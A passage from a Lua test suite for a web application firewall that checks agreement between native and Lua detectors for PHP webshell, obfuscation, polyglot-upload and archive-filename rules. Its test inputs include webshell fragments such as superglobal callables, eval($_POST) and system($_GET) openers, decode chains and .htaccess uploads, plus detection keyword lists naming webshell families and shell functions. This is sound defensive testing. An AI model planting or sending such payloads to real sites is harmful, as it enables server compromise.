  -- not compared: a rule that is off, excluded or not kept; the other still is
  local function skip(rule) return function(c) c.skip_rule_ids = { [rule] = true } end end
  r, a, id, n = ask(NONE, hex .. " " .. b64, nil, skip(438))
  check(n == 1 and N(438).compared == nil and N(437).lua_only == 1, "438 excluded")
  r, a, id, n = ask(NONE, hex .. " " .. b64, nil, skip(437))
  check(id == 438 and n == 1 and N(437).compared == nil and N(438).lua_only == 1, "437 excluded")
  r, a, id, n = ask(NONE, hex .. " " .. b64, nil, function(c) c.critical_only = true end)
  check(r == nil and n == 0 and next(N(437)) == nil and next(N(438)) == nil, "437 / 438, critical_only")
  set_only({ rule_php_encoded_opener = "challenge_v2" })
  r, a, id, n = ask(NONE, hex)
  check(id == 437 and n == 1 and next(N(438)) == nil and N(437).lua_only == 1, "438 disabled")
  set_only({ rule_php_encoded_opener_b64 = "block" })
  r, a, id, n = ask(NONE, b64)
  check(id == 438 and n == 1 and next(N(437)) == nil and N(438).lua_only == 1, "437 disabled")
  set_only(both_on)

  -- /wp-admin/: nothing; its two pre-auth pages compare, 438 logs and 437 is off
  r, a, id, n = ask(NONE, b64, "/wp-admin/admin.php")
  check(r == nil and n == 0 and next(N(438)) == nil, "438, /wp-admin/")
  r, a, id, n = ask(hits(438), b64, "/wp-admin/admin-ajax.php")
  check(id == 438 and a == "logonly" and n == 0 and N(438).both_hit == 1, "438, admin-ajax: " .. tostring(a))
  r, a, id, n = ask(hits(437), hex, "/wp-admin/admin-post.php")
  check(r == nil and n == 0 and N(437).both_hit == 1, "437, admin-post")

  -- native (a later step): the engine's answer decides, 438 first, the modes stay
  cfg.native_source[437], cfg.native_source[438] = "native", "native"
  r, a, id, n = ask(hits(438, 437), "hello")
  check(id == 438 and a == "block" and n == 2, "source native, both: " .. tostring(id))
  r, a, id = ask(hits(437), "hello")
  check(id == 437 and a == "challenge_v2", "source native, 437: " .. tostring(id))
  check(ask(NONE, hex .. " " .. b64) == nil, "source native, the engine clean")
  r, a, id = ask(nil, hex .. " " .. b64)
  check(id == 438, "source native, no line: the Lua twin")
  r, a, id = ask(NONE .. " nr=438", hex .. " " .. b64)
  check(id == 438, "source native, nr=438: its Lua twin")
  r, a, id = ask(hits(438), "hello", "/wp-admin/admin-ajax.php")
  check(id == 438 and a == "logonly", "source native, admin-ajax")
  cfg.native_source[437], cfg.native_source[438] = "shadow", "shadow"
  set_only({ rule_php_file_body = "logonly" })
end

-- ── Rule 434 in shadow ───────────────────────────────────────────────────────
do
  check(cfg.native_source[434] == "shadow", "434 ships in shadow")
  set_only({ rule_php_superglobal_callable = "logonly" })
  waf._native_set_loaded(function(set) return set == SET and 1 or 0 end)
  local function hit(tag) return NONE .. " 434:" .. tag .. ";t=raw;o=0;past=0" end
  local function N() return waf._native_summary.by_id[434] or {} end
  local W, minute = "WAF_BACKDOOR:", 8000
  local function ask(line, body, uri, args, f)
    minute = minute + 1
    ngx.now = function() return minute * 300 end
    waf._native_summary.by_id[434] = nil
    ngx.var.cfm_waf_hits = line
    local c = upload("text/plain", body)
    if uri then c.uri, c.args = uri, args or "" end
    if f then f(c) end
    local n = parity_lines()
    local _, r, _, a, _, id = waf.check(c)
    return r, a, id, parity_lines() - n, logged[#logged] or ""
  end
  local GET, SRV = "x $_GET['c']($_GET['p']);", "$_SERVER['HTTP_X_A'] (1)"
  local r, a, id, n, l = ask(hit("SG_GET_CALL"), GET)
  check(r == W .. "SG_GET_CALL" and a == "logonly" and id == 434 and n == 0 and N().both_hit == 1, "434, both hit: " .. tostring(r))
  r, a, id, n = ask(hit("SG_SERVER_HTTP_CALL"), SRV)
  check(r == W .. "SG_SERVER_HTTP_CALL" and n == 0 and N().both_hit == 1, "434, the last leg: " .. tostring(r))
  r, a, id, n = ask(NONE, "$_GET['c'];")
  check(r == nil and n == 0 and N().agree == 1 and N().both_hit == nil, "434, both miss")

  -- a disagreement: the Lua decides, why= has positions and no byte of the body
  r, a, id, n, l = ask(NONE, GET)
  check(id == 434 and n == 1 and N().lua_only == 1 and l:find("rule=434 lua=SG_GET_CALL native=- ", 1, true)
    and l:sub(-17) == " why=len:25,get:3", "434, Lua only: " .. l)
  r, a, id, n, l = ask(hit("SG_POST_CALL"), "$_POST[a]; $_COOKIE $_SERVER $_REQUEST $_GET")
  check(r == nil and n == 1 and N().native_only == 1
    and l:sub(-56) == " why=len:44,get:40,post:1,request:30,cookie:12,server:21", "434, native only: " .. l)
  r, a, id, n, l = ask(hit("SG_GET_CALL"), SRV)
  check(r == W .. "SG_SERVER_HTTP_CALL" and n == 1 and N().both_hit == 1 and N().differ == 1, "434, another leg: " .. l)
  r, a, id, n, l = ask(hit("SG_GET_CALL"), ("."):rep(2048) .. GET)
  check(r == nil and n == 1 and l:sub(-13) == " why=len:2073", "434: past the 2 KB is not named: " .. l)

  -- the engine cannot say: the Lua alone
  r, a, id, n = ask(NONE .. " nr=434", GET)
  check(id == 434 and n == 0 and N().nr == 1 and N().compared == nil, "434, nr=434")
  r, a, id, n = ask(nil, GET)
  check(id == 434 and n == 0 and N().no_line == 1, "434, no line")
  -- not compared: excluded, critical_only, a known archive upload, disabled
  r, a, id, n = ask(NONE, GET, nil, nil, function(c) c.skip_rule_ids = { [434] = true } end)
  check(r == nil and n == 0 and next(N()) == nil, "434 excluded")
  r, a, id, n = ask(NONE, GET, nil, nil, function(c) c.critical_only = true end)
  check(r == nil and n == 0 and next(N()) == nil, "434, critical_only")
  r, a, id, n = ask(NONE, GET, "/wp-admin/update.php", "action=upload-plugin")
  check(r == nil and n == 0 and next(N()) == nil, "434, a plugin upload")
  waf.set_rule("rule_php_superglobal_callable", "disabled")
  r, a, id, n = ask(hit("SG_GET_CALL"), GET)
  check(r == nil and n == 0 and next(N()) == nil, "434 disabled")
  waf.set_rule("rule_php_superglobal_callable", "logonly")

  -- native (a later step): the engine's tag is the hit
  cfg.native_source[434] = "native"
  r, a, id, n = ask(hit("SG_COOKIE_CALL"), "hello")
  check(r == W .. "SG_COOKIE_CALL" and a == "logonly" and id == 434 and n == 1, "434, source native: " .. tostring(r))
  check(ask(NONE, GET) == nil, "434, source native, the engine clean")
  r, a, id = ask(nil, GET)
  check(id == 434, "434, source native, no line: the Lua twin")
  cfg.native_source[434] = "shadow"
  set_only({ rule_php_file_body = "logonly" })
end

-- ── Rules 431 and 436 in shadow ──────────────────────────────────────────────
do
  local minute = 9000
  waf._native_set_loaded(function(set) return set == SET and 1 or 0 end)
  for _, t in ipairs({
    { 431, "rule_php_char_pool_obfuscation", "CHAR_POOL_BUILDER", "$f = $t[6].$t[7].$t[34];", "$t[1] $t[6].$a[7]",
      "len:24,idx:6,join:6", "len:17,idx:1,join:7" },
    { 436, "rule_php_decode_chain", "DECODE_CHAIN", "gzinflate(Base64_Decode (strrev($p)))", "hex2bin( strrev strrev(",
      "len:37,base64_decode:11,gzinflate:1,strrev:26", "len:23,strrev:17,hex2bin:1" },
  }) do
    local id, name, TAG, hit, miss, hit_why, miss_why = unpack(t, 1, 7)
    local W = "WAF_BACKDOOR:"
    local s = tostring(id)
    check(cfg.native_source[id] == "shadow", s .. " ships in shadow")
    set_only({ [name] = "logonly" })
    local HIT = NONE .. " " .. s .. ":" .. TAG .. ";t=raw;o=0;past=0"
    local function N() return waf._native_summary.by_id[id] or {} end
    local function ask(line, body, uri, args, f)
      minute = minute + 1
      ngx.now = function() return minute * 300 end
      waf._native_summary.by_id[id] = nil
      ngx.var.cfm_waf_hits = line
      local c = upload("text/plain", body)
      if uri then c.uri, c.args = uri, args or "" end
      if f then f(c) end
      local n = parity_lines()
      local _, r, _, a, _, rid = waf.check(c)
      return r, a, rid, parity_lines() - n, logged[#logged] or ""
    end
    local function ends(l, w) return l:sub(-#w - 5) == " why=" .. w end
    local r, a, rid, n, l = ask(HIT, hit)
    check(r == W .. TAG and a == "logonly" and rid == id and n == 0 and N().both_hit == 1, s .. ", both hit: " .. tostring(r))
    r, a, rid, n = ask(NONE, miss)
    check(r == nil and n == 0 and N().agree == 1 and N().both_hit == nil, s .. ", both miss: " .. tostring(r))
    -- a disagreement: the Lua decides, why= has positions and no byte of the body
    r, a, rid, n, l = ask(NONE, hit)
    check(rid == id and n == 1 and N().lua_only == 1 and l:find("rule=" .. s .. " lua=" .. TAG .. " native=- ", 1, true)
      and ends(l, hit_why), s .. ", Lua only: " .. l)
    r, a, rid, n, l = ask(HIT, miss)
    check(r == nil and n == 1 and N().native_only == 1 and ends(l, miss_why), s .. ", native only: " .. l)
    r, a, rid, n, l = ask(HIT, ("."):rep(2048) .. hit)
    check(r == nil and n == 1 and ends(l, "len:" .. 2048 + #hit), s .. ": past the 2 KB is not named: " .. l)
    -- the engine cannot say: the Lua alone
    r, a, rid, n = ask(NONE .. " nr=" .. s, hit)
    check(rid == id and n == 0 and N().nr == 1 and N().compared == nil, s .. ", nr=")
    r, a, rid, n = ask(nil, hit)
    check(rid == id and n == 0 and N().no_line == 1, s .. ", no line")
    -- an older engine leaves the rule out: the Lua alone, no disagreement
    waf._native_set_loaded(function(set, _, i) return set == SET and i ~= id and 1 or 0 end)
    r, a, rid, n = ask(NONE, hit)
    check(rid == id and n == 0 and N().not_loaded == 1 and N().compared == nil, s .. ", not loaded")
    waf._native_set_loaded(function(set) return set == SET and 1 or 0 end)
    -- not compared: excluded, critical_only, disabled, and a known archive upload
    r, a, rid, n = ask(NONE, hit, nil, nil, function(c) c.skip_rule_ids = { [id] = true } end)
    check(r == nil and n == 0 and next(N()) == nil, s .. " excluded")
    r, a, rid, n = ask(NONE, hit, nil, nil, function(c) c.critical_only = true end)
    check(r == nil and n == 0 and next(N()) == nil, s .. ", critical_only")
    r, a, rid, n = ask(NONE, hit, "/wp-admin/update.php", "action=upload-plugin")
    check(r == nil and n == 0 and next(N()) == nil, s .. ", a plugin upload")
    waf.set_rule(name, "disabled")
    r, a, rid, n = ask(HIT, hit)
    check(r == nil and n == 0 and next(N()) == nil, s .. " disabled")
    waf.set_rule(name, "logonly")
    -- native (a later step): the engine's tag is the hit
    cfg.native_source[id] = "native"
    r, a, rid, n = ask(HIT, "hello")
    check(r == W .. TAG and a == "logonly" and rid == id and n == 1, s .. ", source native: " .. tostring(r))
    check(ask(NONE, hit) == nil, s .. ", source native, the engine clean")
    r, a, rid = ask(nil, hit)
    check(rid == id, s .. ", source native, no line: the Lua twin")
    cfg.native_source[id] = "shadow"
  end
  set_only({ rule_php_file_body = "logonly" })
end

-- ── Rules 403, 404, 405, 412, 417 and 439 in shadow ──────────────────────────
do
  local minute = 12000
  waf._native_set_loaded(function(set) return set == SET and 1 or 0 end)
  local FORM, PARTS = "application/x-www-form-urlencoded", "multipart/form-data; boundary=b"
  local function part(head, content)
    return "--b\r\nContent-Disposition: form-data; name=\"f\"" .. head .. "\r\n\r\n" .. content .. "\r\n--b--\r\n"
  end
  local PNG = "; filename=\"a.png\""
  local pad = ("x"):rep(3000)
  local XOR = ("(7)^(8).(9)"):rep(8)
  local cur
  local function N() return waf._native_summary.by_id[cur] or {} end
  local function ask(line, ct, body, f)
    minute = minute + 1
    ngx.now = function() return minute * 300 end
    waf._native_summary.by_id[cur] = nil
    ngx.var.cfm_waf_hits = line
    local c = upload(ct, body)
    if f then f(c) end
    local n = parity_lines()
    local _, r, _, a, _, rid = waf.check(c)
    return r, a, rid, parity_lines() - n, logged[#logged] or ""
  end
  local function ends(l, w) return l:sub(-#w - 5) == " why=" .. w end
  -- id, name, the shipped mode, the reason, the engine's tag, the Lua's (as the
  -- reason has it), the type, a body that hits and its why=, one that does not and
  -- its why=, whether a plugin upload is read
  for _, t in ipairs({
    { 403, "rule_upload_obfuscation", "block", "WAF_UPLOAD_OBFUSCATION:", "OBFUSCATED_4204", "OBFUSCATED:BASE64_DECODE+NEW_FUNCTION+EVAL:score=8",
      PARTS, part(PNG, "Eval(base64_Decode(new Function("), nil, part(PNG, "atob( /e"), nil, false },
    { 404, "rule_php_webshell_body", "block", "WAF_PHP_WEBSHELL_BODY:", "RAW_EVAL_POST", "RAW_EVAL_POST",
      FORM, "a=%3C?php+Eval($_POST[1]", "ct:urlenc,len:24,php:3,post:14,eval:9", "a=<?= $a->exec(", "ct:urlenc,len:15,short:3,exec:11", false },
    { 405, "rule_script_obfuscation", "challenge_v2", "WAF_SCRIPT_OBFUSCATION:", "OBFUSCATED_8180", "OBFUSCATED:CHR_STORM+ATOB+HEX_STORM:score=6",
      "text/plain", ("chr("):rep(6) .. ("\\x"):rep(8) .. "atob(", "ct:text,len:45,atob:41,chr:6,hex:8",
      ("A"):rep(180) .. " a^b charCodeAt(", "ct:text,len:196,codeat:186,xor:182,b64:180", true },
    { 412, "rule_polyglot_upload", "challenge_v2", "WAF_UPLOAD_CONTENT:", "POLYGLOT_PHP", "POLYGLOT_PHP",
      PARTS, part(PNG, "GIF89a<?PHP"), "ct:form,ctl:1,len:87,files:1,joined:0,php:1@68/set/img",
      part("; filename=\"a.txt\"", "<Script <?="), "ct:form,ctl:1,len:87,files:1,joined:0,short:1@68/set/no,script:1@68/set/no", true },
    { 417, "rule_php_webshell_body_deep", "block", "WAF_PHP_WEBSHELL_BODY:DEEP_", "RAW_SYSTEM_GET", "RAW_SYSTEM_GET",
      FORM, pad .. "<?php system($_GET", "ct:urlenc,len:3018,php:3001,get:3014,system:3007", pad .. "<? include_once($a", "ct:urlenc,len:3018,inc1:3004", false },
    { 439, "rule_php_numeric_xor_obfuscation", "challenge_v2", "WAF_BACKDOOR:", "NUMERIC_XOR_OBFUSCATION", "NUMERIC_XOR_OBFUSCATION",
      FORM, "a=" .. XOR, "len:90,run:88@3,xor:8,dot:8,open:24", "(1.5)^2 + (2.5)", "len:15,run:7@1,xor:1,dot:1,open:1", false },
  }) do
    local id, name, mode, W, TAG, SAID, ct, hit, hit_why, miss, miss_why, archives = unpack(t, 1, 12)
    cur = id
    local s = tostring(id)
    check(cfg.native_source[id] == "shadow", s .. " ships in shadow")
    set_only({ [name] = mode })
    local HIT = NONE .. " " .. s .. ":" .. TAG .. ";t=raw;o=0;past=0"
    local r, a, rid, n, l = ask(HIT, ct, hit)
    check(r == W .. SAID and a == mode and rid == id and n == 0 and N().both_hit == 1, s .. ", both hit: " .. tostring(r) .. " " .. l)
    r, a, rid, n = ask(NONE, ct, miss)
    check(r == nil and n == 0 and N().agree == 1 and N().both_hit == nil, s .. ", both miss: " .. tostring(r))
    -- a disagreement: the Lua decides, why= has numbers and fixed words
    r, a, rid, n, l = ask(NONE, ct, hit)
    check(rid == id and a == mode and n == 1 and N().lua_only == 1 and l:find("rule=" .. s .. " lua=" .. SAID .. " native=- ", 1, true)
      and (not hit_why or ends(l, hit_why)), s .. ", Lua only: " .. l)
    r, a, rid, n, l = ask(HIT, ct, miss)
    check(r == nil and n == 1 and N().native_only == 1 and l:find(" native=" .. SAID .. " ", 1, true)
      and (not miss_why or ends(l, miss_why)), s .. ", native only: " .. l)
    -- the engine cannot say, or an older one has no such rule: the Lua alone
    r, a, rid, n = ask(NONE .. " nr=" .. s, ct, hit)
    check(rid == id and n == 0 and N().nr == 1 and N().compared == nil, s .. ", nr=")
    r, a, rid, n = ask(nil, ct, hit)
    check(rid == id and n == 0 and N().no_line == 1, s .. ", no line")
    waf._native_set_loaded(function(set, _, i) return set == SET and i ~= id and 1 or 0 end)
    r, a, rid, n = ask(NONE, ct, hit)
    check(rid == id and a == mode and n == 0 and N().not_loaded == 1 and N().compared == nil, s .. ", not loaded")
    waf._native_set_loaded(function(set) return set == SET and 1 or 0 end)
    -- not compared: excluded, critical_only, disabled, and a plugin upload where
    -- the detector does not run
    r, a, rid, n = ask(NONE, ct, hit, function(c) c.skip_rule_ids = { [id] = true } end)
    check(r == nil and n == 0 and next(N()) == nil, s .. " excluded")
    r, a, rid, n = ask(NONE, ct, hit, function(c) c.critical_only = true end)
    check(r == nil and n == 0 and next(N()) == nil, s .. ", critical_only")
    r, a, rid, n = ask(NONE, ct, hit, function(c) c.uri, c.args = "/wp-admin/update.php", "action=upload-plugin" end)
    if archives then
      check(rid == id and n == 1 and N().lua_only == 1, s .. ", a plugin upload is read")
    else
      check(r == nil and n == 0 and next(N()) == nil, s .. ", a plugin upload")
    end
    waf.set_rule(name, "disabled")
    r, a, rid, n = ask(HIT, ct, hit)
    check(r == nil and n == 0 and next(N()) == nil, s .. " disabled")
    waf.set_rule(name, mode)
    -- native (a later step): the engine's tag is the hit
    cfg.native_source[id] = "native"
    r, a, rid, n = ask(HIT, ct, miss)
    check(r == W .. SAID and a == mode and rid == id and n == 1, s .. ", source native: " .. tostring(r))
    check(ask(NONE, ct, hit) == nil, s .. ", source native, the engine clean")
    r, a, rid = ask(nil, ct, hit)
    check(rid == id, s .. ", source native, no line: the Lua twin")
    cfg.native_source[id] = "shadow"
  end

  -- 417 is compared only where the Lua reads: not a body 404 has read, nor one 404
  -- hit; a short one 404 could not read is
  cur = 417
  local H417 = NONE .. " 417:RAW_EVAL_POST;t=raw;o=0;past=0"
  local EVAL = "<?php eval($_POST[1]"
  set_only({ rule_php_webshell_body = "logonly", rule_php_webshell_body_deep = "block" })
  local r, a, rid, n = ask(NONE .. " 404:RAW_EVAL_POST;t=raw;o=0;past=0 417:RAW_EVAL_POST;t=raw;o=0;past=0", FORM, EVAL .. pad)
  check(rid == 404 and n == 0 and next(N()) == nil, "417: 404 hit")
  r, a, rid, n = ask(H417, FORM, "hello")
  check(r == nil and n == 0 and next(N()) == nil, "417: a short body")
  r, a, rid, n = ask(H417, PARTS, part("", EVAL))
  check(rid == 417 and a == "block" and n == 0 and N().both_hit == 1, "417: a short field: " .. tostring(r))
  -- a hit the engine alone would give 404 leaves the Lua's order as it is
  cfg.native_source[404] = "native"
  r, a, rid = ask(NONE .. " 404:RAW_EVAL;t=raw;o=0;past=0", FORM, pad .. EVAL)
  check(rid == 404 and next(N()) == nil, "404 at native: 417 stands down")
  cfg.native_source[404] = "shadow"

  -- the engine's word for each signal, alone, against the Lua's own
  cur = 405
  set_only({ rule_script_obfuscation = "logonly" })
  local score = require("cfm_waf_util").score_obfuscation_blob
  for bit, text in pairs({
    [0] = ("a"):rep(180), [2] = "base64_decode(", [3] = "gzinflate(", [4] = "str_rot13(", [5] = "hex2bin(",
    [6] = "preg_replace /e", [7] = ("chr("):rep(6), [8] = "atob(", [9] = "new function(", [10] = "string.fromcharcode(",
    [11] = "textdecoder", [12] = "uint8array(", [13] = "charcodeat( a^b", [14] = "eval(", [15] = ("\\x"):rep(8),
  }) do
    local _, _, _, _, l = ask(NONE .. (" 405:OBFUSCATED_%04X;t=raw;o=0;past=0"):format(2 ^ bit), FORM, "hello")
    local want = score(text, 1)
    check(want and l:find(" native=" .. want .. " host=", 1, true), "signal " .. bit .. ": " .. tostring(want) .. ", " .. l)
  end
  local _, _, _, _, l = ask(NONE .. " 405:OBFUSCATED_0003;t=raw;o=0;past=0", FORM, "hello")
  check(l:find(" native=" .. score(("a"):rep(600), 1) .. " ", 1, true), "signal 1: " .. l)
  -- all of them: the line has room for it
  _, _, _, _, l = ask(NONE .. " 405:OBFUSCATED_FFFF;t=raw;o=0;past=0", FORM, "hello")
  check(l:find("+EVAL+HEX_STORM:score=32 host=", 1, true), "every signal: " .. l)
  for _, odd in ipairs({ "OBFUSCATED", "OBFUSCATED_12345", "OBFUSCATED_12" }) do
    _, _, _, _, l = ask(NONE .. " 405:" .. odd .. ";t=raw;o=0;past=0", FORM, "hello")
    check(l:find(" native=" .. odd .. " ", 1, true), "a tag of another shape: " .. l)
  end

  -- the rest of why=
  local det = require("cfm_waf_detectors")
  for _, t in ipairs({
    { "php_webshell_body_why", "Assert( passthru(shell_exec(popen(proc_open(", "", "ct:none,len:44,assert:1,passthru:9,shell_exec:18,popen:29,proc_open:35" },
    { "php_webshell_body_why", "$_get $_REQUEST $_COOKIE $_SERVER include @$a require($a require_once $a", "image/png",
      "ct:other,len:72,get:1,request:7,cookie:17,server:26,inc:35,req:47,req1:58" },
    { "php_webshell_body_why", "b374k c99shell r57shell indoxploit 0byt3m1n1 weevelyshell <title>c99 <title>r57 wso 4.", "a/json",
      "ct:json,len:86,b374k:1,c99shell:7,r57shell:16,indoxploit:25,0byt3m1n1:36,weevelyshell:46,c99t:59,r57t:70,wso:81" },
    { "php_webshell_body_why", ("."):rep(2045) .. "<?php", "a/xml", "ct:xml,len:2050" },
    { "php_webshell_deep_why", "{\"a\":\"\\u003c?php\"}", "text/plain", "ct:text,len:18,php:7" },
    { "php_webshell_deep_why", "\\u003c?php", "text/json", "ct:json,len:10,php:1" },
    { "php_webshell_deep_why", "\\u003c?php", "text/plain", "ct:text,len:10" },
    { "php_webshell_deep_why", part("", EVAL), PARTS, "ct:parts,fields:1,hit:1,len:78,php:1,post:12,eval:7" },
    { "php_webshell_deep_why", part("", "a $_GET"), PARTS, "ct:parts,fields:1,len:65,get:3" },
    { "php_webshell_deep_why", part("", "a"), PARTS, "ct:parts,fields:1,len:59" },
    { "script_obfuscation_why", "base64_decode( gzinflate( gzuncompress( str_rot13( hex2bin( preg_replace /e", "",
      "ct:none,len:75,base64:1,inflate:16,uncompress:27,rot13:41,hex2bin:52,preg:61,e:74" },
    { "script_obfuscation_why", "New Function( String.fromCharCode( TextDecoder Uint8Array( eval(", FORM,
      "ct:urlenc,len:64,function:1,charcode:15,textdecoder:36,uint8array:48,eval:60" },
    { "upload_obfuscation_why", ("."):rep(8190) .. "eval(", PARTS, "ct:parts,len:8195" },
    { "polyglot_upload_why", part("; filename=\"\"", "<?php"), PARTS, "ct:form,ctl:1,len:76,files:1,joined:0,php:1@63/empty/no" },
    { "polyglot_upload_why", "x", "text/plain", "ct:other,ctl:1,len:1,files:0,joined:0" },
    { "php_numeric_xor_why", "abc", "", "len:3" },
    -- several fields: the one that hits, not a later one, nor the first with something in it
    { "php_webshell_deep_why", part("", "$_GET"):gsub("%-%-b%-%-\r\n$", "") .. part("", EVAL):gsub("%-%-b%-%-\r\n$", "") .. part("", "<?php system($_GET"), PARTS,
      "ct:parts,fields:3,hit:2,len:203,php:1,post:12,eval:7" },
    { "php_webshell_deep_why", part("", "$_GET"):gsub("%-%-b%-%-\r\n$", "") .. part("", "$_POST x"), PARTS, "ct:parts,fields:2,len:122,get:1" },
    -- several files: the first with each opener, whole within 64 bytes
    { "polyglot_upload_why", part(PNG, "<?php"):gsub("%-%-b%-%-\r\n$", "") .. part("; filename=\"b\"", "<?php"), PARTS,
      "ct:form,ctl:1,len:151,files:2,joined:0,php:1@68/set/img" },
    { "polyglot_upload_why", part(PNG, ("x"):rep(59) .. "<?php"), PARTS, "ct:form,ctl:1,len:140,files:1,joined:0,php:1@68/set/img" },
    { "polyglot_upload_why", part(PNG, ("x"):rep(60) .. "<?php"), PARTS, "ct:form,ctl:1,len:141,files:1,joined:0" },
    { "php_numeric_xor_why", "1^2 (3)", "", "len:7,run:3@1,xor:1" },
  }) do
    local got = det[t[1]](t[2], { ["content-type"] = t[3] })
    check(got == t[4], t[1] .. ": " .. got .. ", want " .. t[4])
  end

  -- No why= takes long, whatever the client sends: it runs in the request. Each word
  -- they look for with a long run of white space behind it, and long runs alone; the
  -- rules that read 2 KB are given 32 here, so a slow pattern shows. A pattern that
  -- takes the square of the run needs seconds for these; the others a few ms
  local live -- get_config() is a copy
  for i = 1, 60 do
    local k, v = debug.getupvalue(det.php_webshell_deep_why, i)
    if k == "CFG" then live = v end
  end
  local keep = live.php_webshell_max_scan_len
  live.php_webshell_max_scan_len = 32768
  local bodies = {}
  for w in ([[include include_once require require_once eval system die exit print echo function class if for while foreach
    include( require( die( eval( base64_decode( new preg_replace chr( ^ < <? <?= <script <%@ options addtype sethandler auto_prepend_file
    filesize( touch( @touch( wget curl $_get[ $a strrev( $a= " ' " . ". 1^]]):gmatch("%S+") do
    bodies[#bodies + 1] = "<?php $_get " .. w .. (" "):rep(16000) .. "x"
  end
  for c in ("( . ^ 1 a $ \" ' \\ < % = \n"):gmatch("%S+") do bodies[#bodies + 1] = "<?php $_get " .. c:rep(math.floor(32000 / #c)) end
  local n = 0
  for name, f in pairs(det) do
    if name:find("_why$") and name ~= "upload_why_head" then
      n = n + 1
      for _, b in ipairs(bodies) do
        for ct, body in pairs({ ["text/xml"] = b, [PARTS] = part(PNG, b:sub(1, 14000)) .. part("", b:sub(1, 16000)) }) do
          local best
          for _ = 1, 3 do
            local t = os.clock()
            f(body, { ["content-type"] = ct })
            t = os.clock() - t
            if not best or t < best then best = t end
            if best < 0.15 then break end
          end
          check(best < 0.15, ("%s takes %.2f s for %s %q"):format(name, best, ct, b:sub(1, 40)))
        end
      end
    end
  end
  check(n >= 15, "why functions timed: " .. n)
  live.php_webshell_max_scan_len = keep
  set_only({ rule_php_file_body = "logonly" })
end

-- ── Rules 401 and 414 in shadow: the kind of name is compared ────────────────
do
  local minute = 14000
  waf._native_set_loaded(function(set) return set == SET and 1 or 0 end)
  local PARTS = "multipart/form-data; boundary=b"
  local function part(disp, content)
    return "--b\r\nContent-Disposition: form-data; name=\"f\"" .. disp .. "\r\n\r\n" .. content .. "\r\n--b--\r\n"
  end
  local function zip(name)
    return part("; filename=\"icons.zip\"", "PK\3\4" .. ("\0"):rep(22) .. string.char(#name) .. "\0\0\0" .. name .. "data")
  end
  local function joomla(c) c.uri, c.args = "/index.php", "option=com_x&task=asset.uploadCustomIcon" end
  local cur
  local function N() return waf._native_summary.by_id[cur] or {} end
  local function ask(line, body, f, ct)
    minute = minute + 1
    ngx.now = function() return minute * 300 end
    waf._native_summary.by_id[cur] = nil
    ngx.var.cfm_waf_hits = line
    local c = upload(ct or PARTS, body)
    if f then f(c) end
    local n = parity_lines()
    local _, r, _, a, _, rid = waf.check(c)
    return r, a, rid, parity_lines() - n, logged[#logged] or ""
  end
  local function ends(l, w) return l:sub(-#w - 5) == " why=" .. w end
  -- id, name, where, the engine's tag, another of its tags, the Lua's (with the
  -- name), a body that hits and its why=, one that does not and its why=
  for _, t in ipairs({
    { 401, "rule_upload_filename", nil, "UPLOAD_FNAME_HTACCESS", "UPLOAD_FNAME_PHP", "UPLOAD_FNAME:.htaccess:x/.HTAccess",
      part("; filename=\"x/.HTAccess\"", "a"), "ct:form,ctl:1,len:83,files:1,joined:0,names:1,by:quoted,slash:1",
      part("; filename=\"a.png\"", "a filename"), "ct:form,ctl:1,len:86,files:1,joined:0,names:2" },
    { 414, "rule_upload_archive_php", joomla, "ZIP_PHP", "ZIP_PHAR", "ZIP_PHP:fonts/a.php56",
      zip("fonts/A.php56"), "ct:form,ctl:1,len:127,files:1,joined:0,zip:1,dir:0",
      zip("fonts/a.woff"), "ct:form,ctl:1,len:126,files:1,joined:0,zip:1,dir:0" },
  }) do
    local id, name, at, TAG, OTHER, SAID, hit, hit_why, miss, miss_why = unpack(t, 1, 10)
    local s, W = tostring(id), "WAF_UPLOAD_FNAME:"
    cur = id
    local function here(f) return function(c) if at then at(c) end; if f then f(c) end end end
    check(cfg.native_source[id] == "shadow", s .. " ships in shadow")
    set_only({ [name] = "block" })
    local function H(tag) return NONE .. " " .. s .. ":" .. tag .. ";t=raw;o=0;past=0" end
    local r, a, rid, n, l = ask(H(TAG), hit, here())
    check(r == W .. SAID and a == "block" and rid == id and n == 0 and N().both_hit == 1 and N().agree == 1,
      s .. ", both hit: " .. tostring(r) .. " " .. l)
    r, a, rid, n = ask(NONE, miss, here())
    check(r == nil and n == 0 and N().agree == 1 and N().both_hit == nil, s .. ", both miss: " .. tostring(r))
    -- a disagreement: the Lua decides, its hit keeps the name, the line has only the kinds
    r, a, rid, n, l = ask(H(OTHER), hit, here())
    check(r == W .. SAID and n == 1 and N().differ == 1 and N().both_hit == 1
      and l:find("rule=" .. s .. " lua=" .. TAG .. " native=" .. OTHER .. " ", 1, true), s .. ", another kind: " .. l)
    r, a, rid, n, l = ask(NONE, hit, here())
    check(r == W .. SAID and a == "block" and n == 1 and N().lua_only == 1
      and l:find("rule=" .. s .. " lua=" .. TAG .. " native=- ", 1, true) and ends(l, hit_why), s .. ", Lua only: " .. l)
    r, a, rid, n, l = ask(H(TAG), miss, here())
    check(r == nil and n == 1 and N().native_only == 1 and l:find(" lua=- native=" .. TAG .. " ", 1, true)
      and ends(l, miss_why), s .. ", native only: " .. l)
    -- the engine cannot say, or an older one has no such rule: the Lua alone
    r, a, rid, n = ask(NONE .. " nr=" .. s, hit, here())
    check(r == W .. SAID and n == 0 and N().nr == 1 and N().compared == nil, s .. ", nr=")
    r, a, rid, n = ask(nil, hit, here())
    check(r == W .. SAID and n == 0 and N().no_line == 1, s .. ", no line")
    waf._native_set_loaded(function(set, _, i) return set == SET and i ~= id and 1 or 0 end)
    r, a, rid, n = ask(NONE, hit, here())
    check(r == W .. SAID and n == 0 and N().not_loaded == 1 and N().compared == nil, s .. ", not loaded")
    waf._native_set_loaded(function(set) return set == SET and 1 or 0 end)
    -- not compared: excluded, critical_only, disabled, another Content-Type
    r, a, rid, n = ask(NONE, hit, here(function(c) c.skip_rule_ids = { [id] = true } end))
    check(r == nil and n == 0 and next(N()) == nil, s .. " excluded")
    r, a, rid, n = ask(NONE, hit, here(function(c) c.critical_only = true end))
    check(r == nil and n == 0 and next(N()) == nil, s .. ", critical_only")
    r, a, rid, n = ask(NONE, hit, here(), "application/octet-stream")
    check(r == nil and n == 0 and next(N()) == nil, s .. ", not multipart")
    waf.set_rule(name, "disabled")
    r, a, rid, n = ask(H(TAG), hit, here())
    check(r == nil and n == 0 and next(N()) == nil, s .. " disabled")
    waf.set_rule(name, "block")
    -- native (a later step): the engine decides; the hit keeps the Lua's name where
    -- both say the same kind, and is the engine's kind where they do not
    cfg.native_source[id] = "native"
    r, a, rid, n = ask(H(TAG), hit, here())
